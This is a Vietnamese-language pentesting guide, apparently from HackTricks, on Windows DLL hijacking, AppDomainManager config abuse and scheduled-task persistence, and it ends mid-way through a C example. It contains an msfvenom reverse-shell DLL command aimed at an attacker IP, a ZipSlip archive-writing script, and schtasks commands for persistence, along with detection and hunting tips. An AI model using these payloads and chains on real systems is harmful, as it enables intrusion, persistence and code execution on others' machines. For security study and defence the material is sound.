# <span class="translation-source-anchor" id="dll-hijacking"></span>Chiếm quyền DLL

{{#include ../../../banners/hacktricks-training.md}}


## <span class="translation-source-anchor" id="basic-information"></span>Thông tin cơ bản

Chiếm quyền DLL là việc thao túng một ứng dụng đáng tin cậy để ứng dụng tải một DLL độc hại. Thuật ngữ này bao gồm một số chiến thuật như **Giả mạo DLL, Tiêm mã và Tải DLL bên cạnh**. Phương thức này chủ yếu được dùng để thực thi mã, duy trì quyền truy cập và, ít phổ biến hơn, leo thang đặc quyền. Mặc dù ở đây tập trung vào việc leo thang đặc quyền, phương thức chiếm quyền vẫn nhất quán với mọi mục tiêu.

### <span class="translation-source-anchor" id="common-techniques"></span>Các kỹ thuật phổ biến

Có một số phương pháp chiếm quyền DLL; hiệu quả của mỗi phương pháp tùy thuộc vào chiến lược tải DLL của ứng dụng:<sup>[[4]](#references)</sup>

1. **Thay thế DLL**: Thay DLL hợp lệ bằng DLL độc hại, có thể dùng DLL Proxying để duy trì chức năng của DLL gốc.
2. **Chiếm quyền thứ tự tìm kiếm DLL**: Đặt DLL độc hại trong đường dẫn tìm kiếm đứng trước DLL hợp lệ, khai thác thứ tự tìm kiếm của ứng dụng.
3. **Chiếm quyền DLL ảo**: Tạo một DLL độc hại để ứng dụng tải, vì ứng dụng cho rằng đó là một DLL bắt buộc nhưng không tồn tại.
4. **Chuyển hướng DLL**: Sửa đổi các tham số tìm kiếm như `%PATH%` hoặc các tệp `.exe.manifest` / `.exe.local` để hướng ứng dụng đến DLL độc hại.
5. **Thay thế DLL trong WinSxS**: Thay DLL hợp lệ bằng DLL độc hại tương ứng trong thư mục WinSxS; phương pháp này thường gắn với kỹ thuật tải DLL bên cạnh.
6. **Chiếm quyền DLL bằng đường dẫn tương đối**: Đặt DLL độc hại trong thư mục do người dùng kiểm soát cùng với ứng dụng được sao chép, tương tự các kỹ thuật thực thi nhị phân proxy.

Ứng dụng cũng có thể triển khai **bộ tải DLL riêng**. Một tiến trình có đặc quyền có thể liệt kê thư mục con như `Libraries` hoặc `Plugins` rồi chuyển một DLL được chọn cho tiến trình trợ giúp, không phụ thuộc vào thứ tự tìm kiếm DLL thông thường của Windows. Nếu một tài khoản khác có thể tạo tệp trong đúng thư mục đó, hãy xem đây là manh mối cần rà soát: xác minh danh tính tiến trình, ACL hiệu lực của thư mục, quy tắc chọn tệp và thao tác tải có thể được kích hoạt. Thư mục có thể ghi nằm cạnh tệp thực thi không chứng minh rằng tiến trình tải DLL từ thư mục đó.

{{#ref}}
windows-cpython-build-landmark-sys-path-hijacking.md
{{#endref}}

### <span class="translation-source-anchor" id="post-installation-pe-import-grafting"></span>Ghép import PE sau khi cài đặt

Kỹ thuật tải DLL bên cạnh cổ điển giữ nguyên PE đáng tin cậy và chiếm ưu thế trong việc phân giải tên DLL. Ngược lại, **ghép import** sửa đổi một PE đã được chương trình đáng tin cậy tải. Kẻ tấn công thêm một bộ mô tả import cùng các mục tra cứu/IAT liên quan cho DLL do kẻ tấn công kiểm soát. Khi Windows phân giải đệ quy phần phụ thuộc đó, hệ thống ánh xạ DLL được thêm vào và chạy mã khởi tạo của nó bên trong tiến trình vốn hợp lệ. Đây là thao tác sửa đổi PE trên đĩa, không phải thao tác thay thế con trỏ hàm IAT đang hoạt động bằng một hook lúc chạy.<sup>[[31]](#references)[[32]](#references)</sup>

PE bị sửa đổi có thể là một DLL trung gian của nhà cung cấp, chứ không phải tệp thực thi do người dùng hoặc Task Scheduler khởi chạy. Một chuỗi thao tác có thể tái sử dụng là:<sup>[[32]](#references)</sup>

1. Sao chép tệp thực thi hợp lệ cùng các phần phụ thuộc của nó vào một thư mục do kẻ tấn công kiểm soát.
2. Chỉnh sửa cấu trúc import của một dependency để chúng tham chiếu đến DLL độc hại, đồng thời giữ nguyên các export mà dependency cần và hành vi bình thường.
3. Thiết lập mục tự khởi chạy hoặc tác vụ đã lên lịch để chạy tệp thực thi hợp pháp. Trình nạp ánh xạ dependency đã bị chỉnh sửa, sau đó là DLL mới được import. Xem [Nâng quyền bằng Autoruns](../privilege-escalation-with-autorun-binaries.md#scheduled-tasks) để biết cách liệt kê tác vụ.
4. Không đặt tác vụ tốn nhiều tài nguyên trong `DllMain`; trình nạp được quan sát thấy đã tạo một luồng công nhân và tiếp tục giải mã theo từng giai đoạn tại đó.

Điều này khác với việc xâm nhập chuỗi cung ứng từ phía nhà cung cấp: gói của nhà cung cấp vẫn sạch và việc chỉnh sửa import diễn ra sau khi cài đặt. Phân loại mọi mô-đun trong thư mục được triển khai theo từng giai đoạn, không chỉ riêng tệp EXE chủ: so sánh danh sách import và mã băm dependency với bản cài đặt đáng tin cậy, xác minh chữ ký và điều tra các tệp nhị phân của nhà cung cấp được chạy từ những vị trí có thể ghi bất ngờ, chẳng hạn như `C:\ProgramData`. Tác vụ đã lên lịch trỏ đến một trình báo cáo sự cố hoặc trình cập nhật được sao chép vào thư mục như vậy là một đầu mối đặc biệt hữu ích.<sup>[[32]](#references)</sup>


### <span class="translation-source-anchor" id="appdomainmanager-hijacking-execonfig--attacker-assembly"></span>Chiếm quyền AppDomainManager (`<exe>.config` + assembly của kẻ tấn công)

Sideload DLL kiểu cổ điển không phải là cách duy nhất để khiến một tiến trình **.NET Framework** đáng tin cậy nạp mã của kẻ tấn công. Nếu tệp thực thi mục tiêu là ứng dụng **được quản lý** , CLR cũng kiểm tra một **tệp cấu hình ứng dụng** có tên dựa trên tên tệp thực thi (ví dụ: `Setup.exe.config`). Tệp đó có thể khai báo một **AppDomainManager** tùy chỉnh. Nếu cấu hình trỏ đến một assembly do kẻ tấn công kiểm soát được đặt cạnh tệp EXE, CLR sẽ nạp assembly đó **trước đường dẫn mã thông thường của ứng dụng** và chạy bên trong tiến trình đáng tin cậy.<sup>[[24]](#references)</sup>

Theo lược đồ cấu hình .NET Framework của Microsoft, phải có cả `<appDomainManagerAssembly>` và `<appDomainManagerType>` thì trình quản lý tùy chỉnh mới được sử dụng.<sup>[[16]](#references)[[17]](#references)</sup>

Cấu hình tối thiểu:

```xml
<configuration>
  <runtime>
    <appDomainManagerAssembly value="EvilMgr, Version=1.0.0.0, Culture=neutral, PublicKeyToken=null" />
    <appDomainManagerType value="EvilMgr.Loader" />
  </runtime>
</configuration>
```

Trình quản lý tối thiểu:

```csharp
using System; using System.Runtime.InteropServices;
public sealed class Loader : AppDomainManager {
  [DllImport("user32.dll")] static extern int MessageBox(IntPtr h, string t, string c, int m);
  public override void InitializeNewDomain(AppDomainSetup appDomainInfo) {
    MessageBox(IntPtr.Zero, "Loaded inside trusted .NET host", "AppDomain hijack", 0);
  }
}
```

Ghi chú thực tế:
- Đây là thủ pháp đặc thù của **.NET Framework** . Nó phụ thuộc vào việc phân tích cấu hình của CLR, chứ không phụ thuộc vào thứ tự tìm kiếm DLL của Win32.
- Tệp chủ phải thực sự là một **tệp EXE được quản lý**. Phân loại nhanh: `sigcheck -m target.exe`, `corflags target.exe`, hoặc kiểm tra **CLR Runtime Header** trong siêu dữ liệu PE.
- Tên tệp cấu hình phải khớp chính xác với tên tệp thực thi (`<binary>.config`) và thường nằm **cạnh tệp EXE**.
- Cách này hữu ích với **các tệp nhị phân của Microsoft/nhà cung cấp có chữ ký** vì tệp EXE đáng tin cậy vẫn không bị động đến, trong khi assembly .NET độc hại thực thi bên trong tiến trình.
- Nếu đã có sẵn một thư mục cài đặt/cập nhật có thể ghi, có thể dùng chiếm quyền AppDomainManager làm **giai đoạn đầu tiên**, sau đó dùng sideload DLL kiểu cổ điển hoặc nạp phản chiếu cho các giai đoạn tiếp theo.

### <span class="translation-source-anchor" id="signed-appdomainmanager-type-as-a-configuration-file-gadget"></span>Kiểu AppDomainManager có chữ ký làm tiện ích cấu hình

Cách chiếm quyền cấu hình AppDomainManager thông thường ở trên trỏ đến một assembly của kẻ tấn công. Một hướng khác trong .NET Framework sử dụng một **assembly có chữ ký**, được đặt cạnh tệp chủ hoặc có thể được phân giải theo cách khác, trong đó kiểu trình quản lý đọc dữ liệu bổ trợ do kẻ tấn công kiểm soát. Kẻ tấn công vẫn cần kiểm soát `.exe.config` nằm cạnh ứng dụng chủ được quản lý và các tệp phụ; chữ ký của assembly được chọn không khiến dữ liệu cấu hình đầu vào trở nên an toàn. Cơ chế cấu hình là hành vi AppDomainManager đã được xác lập, còn cách nối chuỗi kiểu có chữ ký bên dưới được ghi nhận trong phân tích NetamLoader.<sup>[[16]](#references)[[17]](#references)[[35]](#references)</sup>

Trong chuỗi đó, cấu hình chọn `Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration` từ `Microsoft.HostIntegration.Connectors`. Quá trình khởi tạo tìm `fabric.config` trong thư mục ứng dụng. Một mục `customType` chỉ định `System.Resources.ResXResourceSet` và cung cấp `Resources.resx` làm đối số hàm khởi tạo, dẫn đến bộ phân tích tài nguyên mà không cần phát tán DLL manager do kẻ tấn công tạo ra. Điều này đòi hỏi assembly đã ký liên quan đến AppFabric và các lớp framework được nêu tên phải được phân giải trên máy đích; đây không phải đặc tính phổ quát của mọi EXE được quản lý.<sup>[[35]](#references)</sup> AppDomainManager được cấu hình cũng đòi hỏi ứng dụng có toàn quyền tin cậy; nếu không, CLR sẽ ném `TypeLoadException`.<sup>[[16]](#references)[[17]](#references)</sup>

```xml
<!-- in <host>.exe.config -->
<configuration>
  <runtime>
    <appDomainManagerType value="Microsoft.ApplicationServer.Caching.DataCacheFactoryConfiguration" />
    <appDomainManagerAssembly value="Microsoft.HostIntegration.Connectors, Version=1.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35" />
  </runtime>
</configuration>
```

```xml
<!-- adjacent fabric.config -->
<section name="foo">
  <customType className="System.Resources.ResXResourceSet, System.Windows.Forms, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089(Resources.resx)" />
</section>
```

Nội dung `Resources.resx` là điểm tiếp nhận giải tuần tự hóa, chứ không chỉ là tệp dữ liệu; xem [RESX sang BinaryFormatter và XAML](../../../pentesting-web/deserialization/basic-.net-deserialization-objectdataprovider-gadgets-expandedwrapper-and-json.net.md#resx-resource-parsing-to-binaryformatter-and-xaml). Trong giai đoạn được báo cáo, trình tải XAML cũng tạo khóa AES từ hàm băm SHA-256 của **dòng lệnh đầy đủ của máy chủ đã chuyển thành chữ thường** và dùng 16 byte đầu tiên của blob đã giải mã làm IV. Do đó, phát lại các tệp bằng dòng lệnh khác sẽ khiến giải mã thất bại trước khi XAML tiếp theo được tải.<sup>[[35]](#references)</sup>

### <span class="translation-source-anchor" id="appdomainmanager-as-a-downloader--scheduled-task-bootstrap"></span>AppDomainManager làm trình tải xuống + cơ chế khởi động tác vụ theo lịch

Một kiểu xâm nhập thực tế là ghép EXE được quản lý đáng tin cậy với cả `*.config` độc hại lẫn DLL AppDomainManager độc hại chỉ đóng vai trò **bộ khởi động nhỏ**:<sup>[[25]](#references)</sup>

1. Người dùng khởi chạy trình cài đặt hoặc trình cập nhật .NET đã ký từ một vị trí có vẻ đáng tin, chẳng hạn `%USERPROFILE%\Downloads`.
2. Tệp cấu hình nằm cạnh khiến CLR tải assembly của kẻ tấn công **trước khi** logic ứng dụng hợp pháp bắt đầu chạy.
3. Trình quản lý độc hại thực hiện **kiểm tra đường dẫn** (ví dụ: chỉ tiếp tục nếu EXE máy chủ chạy từ `Downloads`, và chỉ cho phép giai đoạn thứ hai chạy từ `%LOCALAPPDATA%`).
4. Nếu kiểm tra đạt, nó tải phần mềm độc hại thực sự xuống một đường dẫn người dùng có thể ghi, chẳng hạn `%LOCALAPPDATA%\PerfWatson2.exe`, rồi thiết lập tính bền bỉ bằng tác vụ theo lịch.

Vì sao biến thể này đáng chú ý:
- EXE máy chủ đã ký vẫn không thay đổi, vì vậy việc phân loại chỉ băm tệp nhị phân chính có thể bỏ sót sự xâm nhập.
- **Chống phân tích dựa trên đường dẫn** đơn giản khá phổ biến: chuyển bộ ba ZIP/EXE/DLL sang Desktop, Temp hoặc đường dẫn sandbox có thể cố ý làm đứt chuỗi.
- DLL AppDomainManager giai đoạn đầu có thể rất nhỏ và ít gây chú ý, trong khi implant thực sự được tải xuống sau.

Ví dụ tối giản về cơ chế duy trì thường gặp với kiểu này:

```cmd
schtasks /create /tn "GoogleUpdaterTaskSystem140.0.7272.0" /sc onlogon /tr "%LOCALAPPDATA%\PerfWatson2.exe" /rl highest /f
```

Notes:
- ` /rl highest` có nghĩa là **mức cao nhất khả dụng** cho người dùng/phiên đó; riêng tùy chọn này không đảm bảo nâng quyền lên SYSTEM.
- Kỹ thuật này thường được phân loại phù hợp hơn là **thực thi/duy trì thông qua lạm dụng cấu hình .NET** thay vì chiếm quyền tìm kiếm DLL theo thứ tự tìm kiếm do thiếu DLL kiểu cổ điển, dù các đối tượng vận hành thường kết hợp cả hai.

Các điểm cần kiểm tra để phát hiện:
- Các tệp thực thi .NET đã ký được khởi chạy từ **đường dẫn giải nén ZIP**, `Downloads`, `%TEMP%` hoặc thư mục khác mà người dùng có thể ghi, cùng với một **nằm cùng thư mục** `<exe>.config`.
- Các tác vụ đã lên lịch mới có hành động trỏ đến `%LOCALAPPDATA%`, `%APPDATA%` hoặc `Downloads`, với tên giả dạng trình cập nhật của trình duyệt/nhà cung cấp.
- Các tiến trình bootstrap được quản lý, tồn tại trong thời gian ngắn, lập tức tải xuống một EXE khác rồi khởi chạy `schtasks.exe`.
- Các mẫu thoát sớm trừ khi đường dẫn tệp thực thi khớp với thư mục hồ sơ người dùng dự kiến.

### <span class="translation-source-anchor" id="hijacking-an-existing-scheduled-task-to-relaunch-the-sideload-chain"></span>Chiếm quyền một tác vụ đã lên lịch hiện có để khởi chạy lại chuỗi nạp bên.

Để duy trì hiện diện, đừng chỉ tìm **việc tạo tác vụ mới**. Một số nhóm xâm nhập chờ cho đến khi trình cài đặt hợp pháp tạo **tác vụ cập nhật thông thường** , rồi **viết lại hành động của tác vụ** để tên, tác giả và yếu tố kích hoạt hiện có vẫn quen thuộc với đội ngũ phòng thủ.

Quy trình có thể tái sử dụng:
1. Cài đặt/chạy phần mềm hợp pháp và xác định tác vụ mà phần mềm thường tạo.
2. Xuất XML của tác vụ và ghi lại các giá trị `<Exec><Command>` / `<Arguments>` hiện tại.<sup>[[23]](#references)</sup>
3. Chỉ thay thế hành động để tác vụ khởi chạy **EXE máy chủ đáng tin cậy** của bạn từ một thư mục trung chuyển mà người dùng có quyền ghi, sau đó EXE này sẽ nạp bên hoặc nạp qua AppDomain tải trọng thực.
4. Đăng ký lại cùng tên tác vụ thay vì tạo một dấu vết duy trì hiện diện mới dễ bị phát hiện.

```cmd
schtasks /query /tn "<TaskName>" /xml > task.xml
:: edit the <Exec><Command> and optional <Arguments> nodes
schtasks /create /tn "<TaskName>" /xml task.xml /f
```

Vì sao cách này khó bị phát hiện hơn:
- Tên tác vụ vẫn có thể trông hợp pháp (ví dụ: trình cập nhật của nhà cung cấp).
- Dịch vụ **Task Scheduler** khởi chạy tác vụ này, nên việc xác thực tiến trình cha/tổ tiên thường nhận diện được chuỗi lập lịch như mong đợi thay vì `explorer.exe`.
- Các nhóm DFIR chỉ săn tìm **tên tác vụ mới** có thể bỏ sót tác vụ đã được đăng ký từ trước nhưng hành động hiện trỏ đến `%LOCALAPPDATA%`, `%APPDATA%` hoặc một đường dẫn khác do kẻ tấn công kiểm soát.

Các hướng truy tìm nhanh:
- `schtasks /query /fo LIST /v | findstr /i "TaskName Task To Run"`
- `Get-ScheduledTask | % { [pscustomobject]@{TaskName=$_.TaskName; TaskPath=$_.TaskPath; Exec=($_.Actions | % Execute)} }`
- So sánh XML của `C:\Windows\System32\Tasks\*` và siêu dữ liệu `HKLM\SOFTWARE\Microsoft\Windows NT\CurrentVersion\Schedule\TaskCache\Tree\*` với dữ liệu cơ sở.
- Cảnh báo khi **tác vụ cập nhật trông như của nhà cung cấp** chạy từ **các thư mục mà người dùng có quyền ghi** hoặc khởi chạy một EXE .NET có tệp `*.config` nằm cùng thư mục.

> [!TIP]
> Để xem chuỗi từng bước kết hợp kỹ thuật trung chuyển HTML, cấu hình AES-CTR và implant .NET trên nền nạp bên DLL, hãy xem quy trình bên dưới.

{{#ref}}
advanced-html-staged-dll-sideloading.md
{{#endref}}

### <span class="translation-source-anchor" id="binding-a-side-loaded-stage-to-the-service-command-line"></span>Gắn một giai đoạn nạp bên với dòng lệnh của dịch vụ

DLL được nạp bên có thể đòi hỏi nhiều hơn tên EXE máy chủ và tên DLL như dự kiến. Mandiant mô tả một trình nạp gắn việc giải mã tải trọng với một đối số dòng lệnh và tên tệp thực thi máy chủ của nó.<sup>[[33]](#references)</sup> Trong một chuỗi khác về sau, được hỗ trợ bởi dịch vụ, một máy chủ hợp pháp được sao chép đã nạp một `mscoree.dll` nằm cạnh nó, có xuất hàm `LockClrVersion` và chỉ giải mã giai đoạn được nhúng sau khi tạo khóa AES-128 từ đối số dịch vụ và tên cơ sở của tệp thực thi máy chủ. Mỗi đầu vào được cắt ngắn hoặc đệm NUL thành 16 byte; khóa tính theo từng byte là `argument XOR embedded_key XOR executable_basename`, sau đó tải trọng được giải mã bằng AES-CBC không đệm. Đổi tên máy chủ hoặc khởi chạy nó mà không có đối số dự kiến sẽ làm thay đổi khóa và khiến giai đoạn này không thể giải mã, ngay cả khi DLL vẫn được nạp. Giữ nguyên chính xác đối số dòng lệnh và tên cơ sở khi tái tạo hoặc phân tích biến thể này.<sup>[[34]](#references)</sup>

Đây là một **cổng kiểm soát tải trọng được bổ sung trên cơ chế DLL side-loading thông thường**, không phải quy tắc tìm kiếm DLL mới hay bản thân nó là một kỹ thuật leo thang đặc quyền. Ngữ cảnh bảo mật của dịch vụ quyết định cấp đặc quyền đạt được. [Quy trình C2 qua issue/tệp GitHub](../../../generic-methodologies-and-resources/github-issues-and-repository-files-c2.md) được mô tả riêng ở phần sau.<sup>[[34]](#references)</sup>

## <span class="translation-source-anchor" id="finding-missing-dlls"></span>Tìm DLL bị thiếu

Cách phổ biến nhất để tìm các DLL bị thiếu trong hệ thống là chạy [procmon](https://docs.microsoft.com/en-us/sysinternals/downloads/procmon) từ sysinternals, **thiết lập** **2 bộ lọc sau**:

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: Cách phổ biến nhất để tìm các DLL bị thiếu trong hệ thống là chạy procmon từ sysinternals, thiết lập 2 bộ lọc sau](<../../../images/image (961).png>)

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: Cách phổ biến nhất để tìm các DLL bị thiếu trong hệ thống là chạy procmon từ sysinternals, thiết lập 2 bộ lọc sau](<../../../images/image (230).png>)

và chỉ hiển thị **Hoạt động hệ thống tệp**:

![Kỹ thuật phổ biến - Tìm DLL bị thiếu: và chỉ hiển thị Hoạt động hệ thống tệp](<../../../images/image (153).png>)

Nếu bạn đang tìm **các DLL bị thiếu nói chung** , hãy **để** chương trình chạy trong vài **giây**.\
Nếu bạn đang tìm **một DLL bị thiếu trong tệp thực thi cụ thể**, hãy đặt thêm bộ lọc, chẳng hạn như **"Process Name" "contains" `<exec name>`**, chạy chương trình đó rồi dừng ghi lại sự kiện.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="exploiting-missing-dlls"></span>Khai thác DLL bị thiếu

Để leo thang đặc quyền, hãy tìm **DLL mà một tiến trình có đặc quyền cố tải** từ một vị trí mà bạn có thể ghi vào. Điều này có thể xảy ra khi bạn kiểm soát một thư mục được tìm kiếm trước thư mục chứa DLL hợp lệ, hoặc khi DLL được yêu cầu không tồn tại và bạn có thể ghi vào một trong các thư mục được tìm kiếm.

### <span class="translation-source-anchor" id="dll-search-order"></span>Thứ tự tìm kiếm DLL

**Trong** [**tài liệu của Microsoft**](https://docs.microsoft.com/en-us/windows/win32/dlls/dynamic-link-library-search-order#factors-that-affect-searching) **bạn có thể tìm hiểu cụ thể cách tải các DLL.**

**Các ứng dụng Windows** tìm DLL theo một tập hợp **đường dẫn tìm kiếm được xác định trước**, tuân theo một trình tự cụ thể. Lỗ hổng chiếm quyền DLL phát sinh khi một DLL độc hại được đặt có chủ đích trong một thư mục thuộc danh sách này, khiến nó được tải trước DLL chính thống. Để ngăn chặn điều này, hãy đảm bảo ứng dụng sử dụng đường dẫn tuyệt đối khi tham chiếu đến các DLL cần thiết.

Dưới đây là **thứ tự tìm kiếm DLL trên** các hệ thống 32 bit:

1. Thư mục mà ứng dụng được tải từ đó.
2. Thư mục hệ thống. Dùng hàm [**GetSystemDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getsystemdirectorya) để lấy đường dẫn của thư mục này.(_C:\Windows\System32_)
3. Thư mục hệ thống 16 bit. Không có hàm nào lấy được đường dẫn của thư mục này, nhưng thư mục vẫn được tìm kiếm. (_C:\Windows\System_)
4. Thư mục Windows. Dùng hàm [**GetWindowsDirectory**](https://docs.microsoft.com/en-us/windows/desktop/api/sysinfoapi/nf-sysinfoapi-getwindowsdirectorya) để lấy đường dẫn của thư mục này.
   1. (_C:\Windows_)
5. Thư mục hiện tại.
6. Các thư mục được liệt kê trong biến môi trường PATH. Lưu ý rằng danh sách này không bao gồm đường dẫn riêng cho từng ứng dụng được chỉ định bởi khóa đăng ký **App Paths** . Khóa **App Paths** không được sử dụng khi tính đường dẫn tìm kiếm DLL.

Đó là thứ tự tìm kiếm **mặc định** khi bật **SafeDllSearchMode** . Khi tính năng này bị tắt, thư mục hiện tại được đưa lên vị trí thứ hai. Để tắt tính năng này, hãy tạo giá trị đăng ký **HKEY_LOCAL_MACHINE\System\CurrentControlSet\Control\Session Manager**\\**SafeDllSearchMode** và đặt giá trị này thành 0 (mặc định là bật).

Nếu hàm [**LoadLibraryEx**](https://docs.microsoft.com/en-us/windows/desktop/api/LibLoaderAPI/nf-libloaderapi-loadlibraryexa) được gọi với **LOAD_WITH_ALTERED_SEARCH_PATH** , quá trình tìm kiếm bắt đầu trong thư mục của mô-đun thực thi mà **LoadLibraryEx** đang tải.

Cuối cùng, có thể tải DLL bằng đường dẫn tuyệt đối thay vì bằng tên. Trong trường hợp đó, Windows chỉ tìm DLL tại đường dẫn đó; các phần phụ thuộc được yêu cầu bằng tên vẫn tuân theo thứ tự tìm kiếm áp dụng.

Còn có những cách khác để thay đổi thứ tự tìm kiếm, nhưng tôi sẽ không giải thích ở đây.

### <span class="translation-source-anchor" id="chaining-an-arbitrary-file-write-into-a-missing-dll-hijack"></span>Kết hợp kỹ thuật ghi tệp tùy ý với chiếm quyền tải DLL bị thiếu

**Kỹ thuật liên quan:** [chuyển đổi điểm gắn kết được kiểm soát bằng oplock để chống lại hoạt động khắc phục có đặc quyền](../kernel-race-condition-object-manager-slowdown.md#applied-chain-oplock-gated-mount-point-switch-against-privileged-remediation).

1. Dùng bộ lọc **ProcMon** (`Process Name` = EXE mục tiêu, `Path` kết thúc bằng `.dll`, `Result` = `NAME NOT FOUND`) để thu thập tên DLL mà tiến trình tìm kiếm nhưng không tìm thấy.<sup>[[14]](#references)</sup>
2. Nếu tệp nhị phân chạy theo **lịch trình/dịch vụ**, việc đặt một DLL có một trong các tên đó vào **thư mục ứng dụng** (mục số 1 trong thứ tự tìm kiếm) sẽ khiến DLL được tải ở lần chạy tiếp theo. Trong một trường hợp liên quan đến trình quét .NET, tiến trình tìm `hostfxr.dll` trong `C:\samples\app\` trước khi tải bản chính thức từ `C:\Program Files\dotnet\fxr\...`.
3. Tạo DLL tải trọng (ví dụ: shell ngược) có một hàm xuất bất kỳ: `msfvenom -p windows/x64/shell_reverse_tcp LHOST=<attacker_ip> LPORT=443 -f dll -o hostfxr.dll`.
4. Nếu kỹ thuật của bạn là **ghi dữ liệu tùy ý kiểu ZipSlip**, hãy tạo tệp ZIP có mục thoát khỏi thư mục giải nén để DLL được đặt vào thư mục ứng dụng:

```python
import zipfile
with zipfile.ZipFile("slip-shell.zip", "w") as z:
    z.writestr("../app/hostfxr.dll", open("hostfxr.dll","rb").read())
```

5. Đưa kho lưu trữ vào hộp thư đến/chia sẻ được theo dõi; khi tác vụ đã lên lịch khởi chạy lại tiến trình, tiến trình sẽ tải DLL độc hại và thực thi mã của bạn dưới tài khoản dịch vụ.

### <span class="translation-source-anchor" id="configuration-driven-placement-into-a-dll-side-load-directory"></span>Đặt tệp vào thư mục tải DLL phụ thông qua cấu hình

Một **cấu hình tài nguyên** được tải từ xa, chứ không chỉ riêng tệp kê khai cập nhật tệp thực thi, có thể xác định nơi ứng dụng lưu các tệp đã tải xuống. Trong các phiên bản Sogou Input Method trên Windows bị ảnh hưởng trước 16.10, `SGTool.exe --appid=scdreg -update` đã tải cấu hình biểu tượng từ điển có thương hiệu qua HTTP. Phản hồi sử dụng AES-256-CBC với khóa và IV được nhúng trong `SGTool.exe`, vì vậy mã hóa không xác thực máy chủ. Kẻ tấn công kiểm soát việc phân giải DNS hoặc phản hồi HTTP có thể cung cấp cấu hình mã hóa thay thế. Các URL tải xuống, giá trị `md5` tương ứng và trường đích `icon` có thể được thay đổi đồng thời; checksum xác thực các tệp do kẻ tấn công chọn chứ không xác minh nguồn gốc từ nhà cung cấp.<sup>[[36]](#references)</sup>

Theo dấu **trường cấu hình → tệp đã lưu → yếu tố kích hoạt thực thi**. Trong trường hợp này, các mục biểu tượng giả mạo đã lưu một tệp thực thi có chữ ký dưới tên `\SogouInput\Components\SogouComMgr.exe` và một DLL dưới tên `\SogouInput\Components\libcef.dll`. Một lần cài đặt hoặc tải thành phần sau đó đã khởi chạy trình quản lý bị thay thế, trình này tải DLL nằm cạnh nó. Ngoài ra, trình quản lý hợp pháp có thể khởi chạy tệp thực thi trợ giúp được đặt sẵn trong thư mục `\Components\biz_center\<version_number>\` có đánh số phiên bản khi xử lý `-invoke BizCenterComBundle BizCenterCom`; sau đó, tệp trợ giúp tải DLL nằm cạnh nó theo cơ chế side-loading. Không thể sử dụng đồng thời hai cách này: cách thứ nhất thay thế trình quản lý cần thiết cho cách thứ hai. Cả hai đều có thể làm gián đoạn ứng dụng, và phiên bản thành phần mới có thể bỏ qua thư mục có đánh số phiên bản được đặt sẵn. Việc thực thi diễn ra trong ngữ cảnh của thành phần, không mặc nhiên có đặc quyền nâng cao. Để biết về ranh giới siêu dữ liệu/checksum liên quan không cần xác thực, xem [chiếm quyền trình cập nhật tự động](../abusing-auto-updaters-and-ipc.md#2-hijacking-the-update-channel-to-run-code-as-system).<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="forcing-sideloading-via-rtl_user_process_parametersdllpath"></span>Ép side-loading thông qua RTL_USER_PROCESS_PARAMETERS.DllPath

Một cách nâng cao để tác động một cách xác định đến đường dẫn tìm kiếm DLL của một tiến trình mới được tạo là đặt trường DllPath trong RTL_USER_PROCESS_PARAMETERS khi tạo tiến trình bằng các API gốc của ntdll. Bằng cách cung cấp tại đây một thư mục do kẻ tấn công kiểm soát, có thể buộc tiến trình đích tải DLL độc hại từ thư mục đó khi phân giải DLL được nhập theo tên (không có đường dẫn tuyệt đối và không dùng các cờ tải an toàn).

Ý tưởng chính
- Tạo các tham số tiến trình bằng RtlCreateProcessParametersEx và cung cấp DllPath tùy chỉnh trỏ đến thư mục do bạn kiểm soát (ví dụ: thư mục chứa dropper/unpacker của bạn).
- Tạo tiến trình bằng RtlCreateUserProcess. Khi tệp nhị phân đích phân giải DLL theo tên, trình tải sẽ tham chiếu DllPath được cung cấp này trong quá trình phân giải, cho phép side-loading đáng tin cậy ngay cả khi DLL độc hại không nằm cùng thư mục với EXE đích.

Notes/limitations
- Điều này ảnh hưởng đến tiến trình con đang được tạo; khác với SetDllDirectory, vốn chỉ ảnh hưởng đến tiến trình hiện tại.
- Đích phải nhập hoặc gọi LoadLibrary một DLL theo tên (không có đường dẫn tuyệt đối và không sử dụng LOAD_LIBRARY_SEARCH_SYSTEM32/SetDefaultDllDirectories).
- Không thể chiếm quyền KnownDLLs và các đường dẫn tuyệt đối được mã hóa cứng. Các export chuyển tiếp và SxS có thể làm thay đổi thứ tự ưu tiên.

Ví dụ C tối giản (ntdll, chuỗi wide, xử lý lỗi đơn giản hóa):

<details>
<summary>Ví dụ C đầy đủ: ép side-loading DLL thông qua RTL_USER_PROCESS_PARAMETERS.DllPath</summary>

```c
#include <windows.h>
#include <winternl.h>
#pragma comment(lib, "ntdll.lib")

// Prototype (not in winternl.h in older SDKs)
typedef NTSTATUS (NTAPI *RtlCreateProcessParametersEx_t)(
    PRTL_USER_PROCESS_PARAMETERS *pProcessParameters,
    PUNICODE_STRING ImagePathName,
    PUNICODE_STRING DllPath,
    PUNICODE_STRING CurrentDirectory,
    PUNICODE_STRING CommandLine,
    PVOID Environment,
    PUNICODE_STRING WindowTitle,
    PUNICODE_STRING DesktopInfo,
    PUNICODE_STRING ShellInfo,
    PUNICODE_STRING RuntimeData,
    ULONG Flags
);

typedef NTSTATUS (NTAPI *RtlCreateUserProcess_t)(
    PUNICODE_STRING NtImagePathName,
    ULONG Attributes,
    PRTL_USER_PROCESS_PARAMETERS ProcessParameters,
    PSECURITY_DESCRIPTOR ProcessSecurityDescriptor,
    PSECURITY_DESCRIPTOR ThreadSecurityDescriptor,
    HANDLE ParentProcess,
    BOOLEAN InheritHandles,
    HANDLE DebugPort,
    HANDLE ExceptionPort,
    PRTL_USER_PROCESS_INFORMATION ProcessInformation
);

static void DirFromModule(HMODULE h, wchar_t *out, DWORD cch) {
    DWORD n = GetModuleFileNameW(h, out, cch);
    for (DWORD i=n; i>0; --i) if (out[i-1] == L'\\') { out[i-1] = 0; break; }
}

int wmain(void) {
    // Target Microsoft-signed, DLL-hijackable binary (example)
    const wchar_t *image = L"\\??\\C:\\Program Files\\Windows Defender Advanced Threat Protection\\SenseSampleUploader.exe";

